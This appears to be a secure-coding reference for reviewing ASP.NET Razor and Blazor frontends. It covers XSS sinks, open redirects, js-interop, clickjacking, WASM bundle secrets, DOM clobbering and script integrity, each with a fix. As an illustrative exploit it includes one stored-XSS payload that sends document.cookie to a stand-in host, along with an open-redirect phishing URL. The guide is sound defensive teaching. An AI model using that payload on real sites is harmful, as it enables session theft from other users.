# Frontend / Client-Rendered Surface

Razor's `@` and Blazor's component rendering encode by default — most XSS
findings here are a developer *opting out* of that encoding (`Html.Raw`,
`MarkupString`) for a request-derived value. The other recurring theme is
Blazor WebAssembly: it is a SPA shipped as a downloadable, decompilable
binary, not a server with a view layer — anything in it is public.

## §XSS — sinks and the fix

**Sinks** (all bypass automatic HTML encoding):

| Sink | Where |
|---|---|
| `@Html.Raw(value)` | Razor views / Razor Pages |
| `new MarkupString(value)` / `@((MarkupString)value)` | Blazor components |
| `[AllowHtml]`, old `ValidateInput(false)` (ASP.NET MVC/Web Forms holdovers) | Controllers/Pages |
| `innerHTML`, `outerHTML`, `document.write`, `insertAdjacentHTML` | any JS shipped in `wwwroot/` |
| `eval`, `new Function`, `setTimeout`/`setInterval(string)` | any JS shipped in `wwwroot/` |

```csharp
// VULNERABLE — Razor Page renders attacker-controlled HTML verbatim
<div class="comment">@Html.Raw(comment.BodyHtml)</div>
```

```razor
@* VULNERABLE — Blazor: MarkupString skips encoding entirely *@
<div class="comment">@((MarkupString)comment.BodyHtml)</div>
```

Exploit: a comment body of `<img src=x onerror="fetch('https://evil/?c='+document.cookie)">`
executes for every viewer — stored XSS, full session takeover if the
session cookie isn't `HttpOnly`.

**Fix** — don't store/render raw HTML from users. If rich text is a hard
requirement, sanitize server-side on write *and* before render with a
vetted library (`HtmlSanitizer` / `Ganss.Xss`, allowlist-based):

```csharp
var sanitizer = new HtmlSanitizer(); // default allowlist: safe tags/attrs only
var safeHtml = sanitizer.Sanitize(comment.BodyHtml);
```

```razor
<div class="comment">@((MarkupString)safeHtml)</div>
```

`@Html.Raw`/`MarkupString` on a value that is *never* request-derived
(a CMS field only admins can edit, already sanitized on write) is fine —
state that provenance explicitly when ruling it out.

## §URL / navigation sinks

- **`javascript:`/`data:` URLs** — an `<a href="@comment.Url">` where `Url`
  is attacker-supplied can be `javascript:fetch(...)`. Validate the scheme
  is `http`/`https` before rendering as a link or `Location` header.
- **`target="_blank"` without `rel`** — the opened page gets `window.opener`
  and can navigate the parent (tabnabbing). Always pair with
  `rel="noopener noreferrer"`.
- **Open redirect** — `return Redirect(returnUrl)` /
  `RedirectToAction(name, new { returnUrl })` where `returnUrl` comes from
  the query string is a classic phishing primitive (`/login?returnUrl=
  https://evil.example`). Fix: `LocalRedirect(returnUrl)` (throws on a
  non-local URL) or validate against an allowlist of paths before calling
  `Redirect`.

```csharp
// VULNERABLE
return Redirect(returnUrl);

// FIXED — throws BadHttpRequestException if returnUrl isn't a local path
return LocalRedirect(returnUrl);
```

## §js-interop — `IJSRuntime`, `[JSInvokable]`, `postMessage`

- **`IJSRuntime.InvokeVoidAsync("eval", value)`** (or any interop call that
  hands a request-derived string to `eval`/`Function`/`innerHTML` on the JS
  side) is XSS/JS injection with extra steps. The fix is the same as §XSS:
  never build executable JS or HTML from request data.
- **`[JSInvokable]` static/instance methods** are callable from *any* JS
  running in that page's context — including injected/third-party JS if an
  XSS exists elsewhere. Treat every `[JSInvokable]` method as a public
  endpoint (SKILL.md rule 8): validate its arguments and re-check
  authorization, don't assume "only my Blazor code calls this."
- **`postMessage`** — if a Blazor WASM app is embedded in an iframe (yours
  or a partner's) and listens for `message` events, verify
  `event.origin` against an exact allowlist before acting on `event.data`.
  A missing/wildcard origin check lets any page that can frame yours send
  it commands.

## §Clickjacking & framing

If a page performs a sensitive action via a simple click (delete, transfer,
change-email confirmation), an attacker can frame it in a transparent iframe
and trick the user into clicking through. Defense is response headers, not
JS:

- `Content-Security-Policy: frame-ancestors 'none'` (or a specific allowlist
  if legitimate embedding is required) — primary defense.
- `X-Frame-Options: DENY` — legacy fallback for browsers that ignore CSP
  framing.

See `templates/security-headers.md`. For Blazor Server, also remember the
SignalR circuit is tied to the page — a clickjacked click can still trigger
a real server-side event handler over that circuit, so this is not "just a
UI problem."

## §Secrets in the client bundle (Blazor WASM)

A Blazor **WebAssembly** app is a static SPA: its `.dll`/`.wasm` files,
`wwwroot/appsettings.json`, and anything wired up in its `Program.cs` ship to
every visitor's browser and can be inspected with browser devtools or
decompiled (`ilspycmd`, `dotnet-trimmer` output is still readable IL). There
is no "server-side" inside a WASM app.

- **No connection strings, API keys, or signing secrets** in
  `wwwroot/appsettings.json` or any `.Client`-project configuration. If the
  WASM app needs an API key for a third-party service, proxy that call
  through your authenticated backend instead.
- **`IConfiguration` injected into WASM DI** only ever contains what's in
  `wwwroot/appsettings*.json` plus build-time `#if` constants — both are
  public. A value being "in config" does not make it private in WASM the way
  it would in a server app.
- **Blazor Server** doesn't ship a bundle of secrets the same way, but a
  component that renders user-A's data during prerendering *before* the auth
  check resolves can leak it into the initial HTML sent to user B. Don't put
  data-fetching ahead of the authorization check in `OnInitializedAsync`.

A secret found in either place is compromised the moment it shipped — rotate
it; deleting it from the next build does not un-expose the previous one.

## §DOM clobbering & prototype pollution

Mostly relevant if the app ships hand-written JS interop helpers in
`wwwroot/js/`:

- **DOM clobbering** — if interop JS reads a global like `window.config` or
  `document.someId`, an attacker who can inject HTML (even where script tags
  are blocked by CSP) can define `<a id="config" name="isAdmin">` and have
  `window.config`/`document.someId` resolve to that DOM node instead of the
  intended value, corrupting logic that does `if (window.config.isAdmin)`.
- **Prototype pollution** — any interop helper that does a recursive
  merge/`Object.assign` of JSON parsed from a URL/`postMessage`/storage into
  a shared object can have `__proto__`/`constructor.prototype` keys injected,
  polluting `Object.prototype` for the whole page. Use `Object.create(null)`
  or `Map` for such merges, or a library with documented pollution
  protection.

## §Third-party scripts & SRI

Every `<script src="https://cdn...">` in `App.razor`/`_Host.cshtml`/
`_Layout.cshtml`/`wwwroot/index.html` (WASM) is code execution at the CDN's
discretion — if the CDN or the script is compromised, so is your app. Pin a
version and add Subresource Integrity:

```html
<script src="https://cdn.example.com/lib@4.2.1/lib.min.js"
        integrity="sha384-..." crossorigin="anonymous"></script>
```

No `integrity` on a third-party `<script>` is at least a Low finding;
upgrade based on what the script can do (analytics vs. a payment widget).

## Quick triage table

| You see | Check |
|---|---|
| `Html.Raw`, `MarkupString`, `[AllowHtml]` on request-derived data | §XSS — sanitizer in the path? |
| `<a href>`/`Redirect`/`RedirectToAction` built from user input | §URL — scheme/local-path validated? |
| `target="_blank"` | §URL — `rel="noopener noreferrer"` present? |
| `IJSRuntime.InvokeAsync("eval", ...)` or `[JSInvokable]` | §js-interop — arguments validated, authz re-checked? |
| Page expected to be embeddable, or handles a sensitive click | §Clickjacking — CSP `frame-ancestors`/`X-Frame-Options` set? |
| Anything in a `.Client`/WASM project's `appsettings*.json` or `Program.cs` | §Secrets — could this be a key/connection string? |
| Hand-written JS in `wwwroot/js/` reading globals or merging JSON | §DOM clobbering / prototype pollution |
| `<script src="https://...">` in a layout/host page | §Third-party — `integrity` + `crossorigin` set? |
